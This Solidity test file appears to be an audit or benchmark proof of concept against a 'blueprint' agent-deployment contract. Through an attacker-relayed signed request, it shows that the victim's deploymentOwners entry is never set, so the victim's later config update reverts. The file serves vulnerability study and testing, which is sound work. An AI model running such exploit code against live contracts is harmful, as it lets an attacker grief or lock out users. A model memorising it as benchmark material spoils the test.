// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L01_r1 is ExhibitHarness {
    address constant WORKER = address(0x1234);
    uint256 constant VICTIM_PK = 0xA11CE;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createOwnedRequest(address victim, bytes32 pid) private returns (bytes32 req) {
        vm.prank(victim);
        req = blueprint.createAgentWithToken(pid, "proposal1", address(0), "url1", address(mockToken));
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid, req);
    }

    function _createSignedRequest(address relayer, bytes32 pid) private returns (bytes32 req) {
        string memory prop = "proposal2";
        string memory url = "url2";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        req = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, prop, url, sig);
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _createOwnedRequest(victim, pid1);
        bytes memory data1 = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken), pid1, req1, "updated1"
        );

        vm.prank(victim);
        bool okBefore = _probe("updateConfig", address(blueprint), data1);

        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _createSignedRequest(attacker, pid2);
        bytes memory data2 = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken), pid2, req2, "updated2"
        );

        vm.prank(victim);
        bool okAfter = _probe("updateConfig", address(blueprint), data2);

        assertTrue(okBefore, "normal owned request update should succeed");
        assertFalse(okAfter, "signed request update should revert due to missing deploymentOwners");
    }
}
